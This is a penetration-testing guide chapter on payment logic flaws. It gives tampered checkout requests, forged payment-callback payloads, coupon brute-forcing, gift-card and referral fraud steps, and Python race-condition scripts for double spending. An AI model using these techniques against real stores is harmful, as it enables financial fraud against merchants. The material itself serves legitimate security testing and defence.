# Payment and Transaction Manipulation

> **OWASP Mapping:** WSTG-BUSL-06 — Test for the Circumvention of Work Flows
> **OWASP Top 10:** A04:2021 — Insecure Design
> **CWE:** CWE-840 — Business Logic Errors
> **Detection Risk:** Low
> **Impact Risk:** Critical

---

## Strategic Overview

Payment manipulation attacks target the financial transaction logic of web applications. These vulnerabilities arise when applications trust client-supplied financial data, fail to atomically validate and process transactions, or implement insufficient server-side controls on pricing, discounts, and payment flow. The impact is directly financial -- attackers can purchase goods at reduced prices, generate fraudulent credits, or bypass payment entirely.

Payment logic is particularly susceptible because it often involves multiple systems (web application, payment gateway, inventory management, shipping) that must coordinate correctly. Each system boundary introduces opportunities for manipulation. A pentester who understands the full payment lifecycle -- from cart to fulfillment -- can identify gaps where financial integrity is not enforced.

The detection risk is low because payment manipulation typically involves valid requests with plausible-looking data. A price changed from $499.99 to $4.99 is still a syntactically valid price. Only business-level monitoring that knows the expected price can flag the discrepancy.

---

## Technical Deep-Dive

### Price Parameter Tampering

The most direct payment attack occurs when the application includes price data in client-controllable parameters.

**Hidden form fields:**
```html
<form action="/checkout" method="POST">
  <input type="hidden" name="product_id" value="1234">
  <input type="hidden" name="price" value="499.99">
  <input type="hidden" name="currency" value="USD">
  <input type="submit" value="Buy Now">
</form>
```

Intercept and modify the POST request:
```http
POST /checkout HTTP/1.1
Content-Type: application/x-www-form-urlencoded

product_id=1234&price=0.01&currency=USD
```

**JSON API payloads:**
```json
{
  "items": [
    {"id": 1234, "quantity": 1, "unit_price": 0.01}
  ],
  "total": 0.01
}
```

**Testing approach:**
1. Capture a legitimate purchase request
2. Identify all price-related parameters (unit price, subtotal, total, tax, shipping)
3. Modify each independently and in combination
4. Check whether the server recalculates or trusts the client values
5. Verify the final charge on the payment gateway matches the manipulated value

### Currency Manipulation and Rounding Exploitation

**Currency code swapping:**
```http
POST /api/checkout HTTP/1.1

{"amount": 100, "currency": "JPY"}
```

If the application processes 100 JPY (approximately $0.67 USD) but fulfills a $100 USD order, the attacker profits from the exchange rate difference.

**Rounding exploitation:**
When applications round fractional cents, systematic exploitation is possible:

```
Item price: $1.005 (rounded to $1.01 when displayed)
Purchase 100 items: actual total = $100.50
If application rounds each item individually: 100 x $1.01 = $101.00
If application rounds the total: $100.50

Test: Does the application charge $100.50 or $101.00?
Can you buy 1000 items at $1.004 (rounds to $1.00 each) = $1,000 vs actual $1,004?
```

**Currency precision attacks:**
Some systems truncate rather than round. Sending `$1.999` might be stored as `$1.99`, saving $0.009 per transaction. At scale, this matters.

### Discount and Coupon Exploitation

**Coupon stacking:**
```http
POST /api/apply-coupon HTTP/1.1
{"code": "SAVE20"}

POST /api/apply-coupon HTTP/1.1
{"code": "WELCOME10"}
```

Test whether multiple coupons can be applied when the business logic intends only one.

**Coupon reuse:**
```
1. Apply coupon "SINGLE-USE-50OFF" to order
2. Cancel or abandon the order
3. Apply the same coupon to a new order
4. Does the system mark it as used on application or on order completion?
```

**Coupon brute-forcing:**
If coupon codes follow a predictable pattern (SAVE2024-001, SAVE2024-002), use Intruder to enumerate valid codes:
```
GET /api/validate-coupon?code=SAVE2024-$001-999$ HTTP/1.1
```

**Referral/loyalty abuse:**
```
1. Create account A, get referral code
2. Create account B using A's referral code
3. Account A gets $10 credit
4. Repeat with accounts C, D, E...
5. Transfer all credits to account A
```

### Negative Quantity and Price Attacks

**Negative quantity in cart:**
```json
{
  "items": [
    {"id": 1234, "quantity": 1, "price": 499.99},
    {"id": 5678, "quantity": -1, "price": 999.99}
  ]
}
```

Expected total: $499.99. Actual total if negatives are processed: $499.99 - $999.99 = -$500.00. The system may issue a refund or credit.

**Zero-quantity orders:**
```json
{"id": 1234, "quantity": 0, "price": 499.99}
```

Does the system process a $0 order and still fulfill it?

**Integer overflow in quantity:**
```json
{"quantity": 2147483647}
```

If the total overflows a 32-bit integer, it may wrap to a negative number, resulting in a credit.

### Tax Calculation Manipulation

```json
{
  "subtotal": 100.00,
  "tax": 0.00,
  "total": 100.00,
  "shipping_state": "OR"
}
```

If the application trusts the client-supplied tax value or shipping address for tax calculation:
- Set tax to zero regardless of jurisdiction
- Use a tax-exempt jurisdiction code
- Modify the tax rate parameter directly

Test whether the server independently calculates tax based on the verified shipping address.

### Shipping Cost Bypass

```http
POST /api/calculate-shipping HTTP/1.1
{"method": "standard", "cost": 0.00}

POST /api/calculate-shipping HTTP/1.1
{"method": "express", "cost": 0.00}
```

**Testing vectors:**
- Set shipping cost to zero
- Select express shipping but submit standard shipping price
- Modify the shipping method after cost calculation but before final checkout
- Use a free shipping coupon, then change the shipping method while retaining the zero cost

### Gift Card and Credit Balance Exploitation

**Gift card balance manipulation:**
```
1. Purchase $10 gift card
2. Redeem gift card on $50 order (partial payment)
3. Intercept the request: modify gift_card_amount from 10.00 to 50.00
4. Does the server verify the actual card balance?
```

**Credit transfer loops:**
```
1. Account A has $100 store credit
2. Purchase $100 gift card using store credit
3. Redeem gift card on Account B
4. Account B purchases $100 gift card
5. Redeem on Account A
6. Net result: both accounts show $100 credit from one original $100
```

**Negative gift card application:**
```json
{"gift_card_code": "GIFTCARD123", "amount": -50.00}
```

Applying a negative gift card amount might add to the balance rather than subtract.

### Payment Gateway Callback Manipulation

Most payment flows use a callback (webhook) from the payment gateway to confirm successful payment:

```
Application --> Gateway: "Charge $499.99"
User --> Gateway: Completes payment
Gateway --> Application: "Payment successful for $499.99"
Application: Fulfills order
```

**Attack vectors:**

1. **Callback replay**: Capture a successful callback and replay it for a new order
2. **Callback forgery**: If the callback URL is predictable and not signed, forge a success notification
3. **Amount mismatch**: Pay $0.01 at the gateway but the callback only confirms "payment successful" without the amount
4. **Callback race**: Access the post-payment page before the callback arrives, exploiting an optimistic UI

**Testing the callback:**
```http
POST /api/payment-callback HTTP/1.1
Content-Type: application/json

{
  "transaction_id": "TXN-12345",
  "status": "success",
  "amount": 499.99,
  "signature": "previously_captured_signature"
}
```

Check whether the application validates:
- The signature against the current transaction (not a replayed one)
- The amount matches what was originally requested
- The transaction ID corresponds to a pending order
- The callback originates from the gateway's IP range

### Race Conditions in Payment Processing

**Double-spending attack:**
```python
import threading
import requests

def purchase(session):
    session.post("https://target.com/api/checkout", json={
        "payment_method": "store_credit",
        "amount": 100.00
    })

session = requests.Session()
session.cookies.set("session", "valid_session_token")

# Send multiple checkout requests simultaneously
threads = [threading.Thread(target=purchase, args=(session,)) for _ in range(10)]
for t in threads:
    t.start()
for t in threads:
    t.join()
```

If the balance check and deduction are not atomic, multiple concurrent requests may each pass the balance check before any deduction occurs.

**Turbo Intruder approach:**
```python
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint,
                          concurrentConnections=20,
                          requestsPerConnection=1,
                          pipeline=False)
    for i in range(20):
        engine.queue(target.req, gate='race')
    engine.openGate('race')

def handleResponse(req, interesting):
    table.add(req)
```

### Partial Payment Bypass

Some applications process orders in stages where payment verification is separate from fulfillment:

```
1. Add items to cart ($500 total)
2. Enter payment details
3. Submit payment for $500
4. Intercept: modify one item's quantity to 10x after payment but before fulfillment
5. Order confirmation shows $500 paid, but 10x items ship
```

**Alternative: partial payment acceptance:**
```
1. Order total: $500
2. Pay with two methods: $250 gift card + $250 credit card
3. Gift card payment succeeds
4. Credit card payment fails
5. Does the order proceed with only $250 paid?
```

### Burp Suite Techniques

**Repeater for Price Manipulation:**
1. Complete a legitimate purchase flow, capturing every request
2. Send the checkout/payment request to Repeater
3. Systematically modify each financial parameter: price, quantity, tax, shipping, total, discount
4. Compare server responses for each manipulation
5. Check whether the payment gateway receives the original or manipulated amount

**Intruder for Coupon Brute Force:**
1. Capture a coupon validation request
2. Send to Intruder, mark the coupon code as the injection point
3. Use a wordlist of common coupon patterns or sequential codes
4. Filter responses by status code or response length to identify valid coupons
5. Check for rate limiting on coupon validation endpoints

---

## Detection & Mitigation Awareness

**Detection indicators:**
- Orders with amounts significantly below the expected price for items purchased
- Multiple coupon applications to a single order
- Payment callback requests from unexpected source IPs
- Unusual patterns in gift card redemption (circular transfers)
- Orders where the client-submitted total differs from server-calculated total

**Server-side defenses pentesters will encounter:**
- All prices calculated server-side from product catalog (client price values ignored)
- Cryptographic signing of cart contents between steps
- Payment gateway integration that verifies amount matches the original charge request
- Atomic transactions with row-level locking for balance operations
- Idempotency keys preventing duplicate payment processing

---

## Cross-References

- [Race Conditions](../08-server-side-attacks/race-conditions.md) -- timing attacks on payment processing
- [Workflow Bypass](workflow-bypass.md) -- skipping payment steps entirely
- [Logic Flaw Methodology](logic-flaw-methodology.md) -- systematic approach to finding payment logic issues
- [REST API Testing](../09-api-and-modern-stack/rest-api-testing.md) -- API-level payment parameter manipulation

---

## References

- OWASP WSTG: WSTG-BUSL-06 Test for the Circumvention of Work Flows
- CWE-840: Business Logic Errors
- PortSwigger Research: "Race Conditions in Web Applications"
- "Real-World Bug Hunting" by Peter Yaworski -- Payment Logic chapters
- HackerOne Disclosed Reports: Payment manipulation category
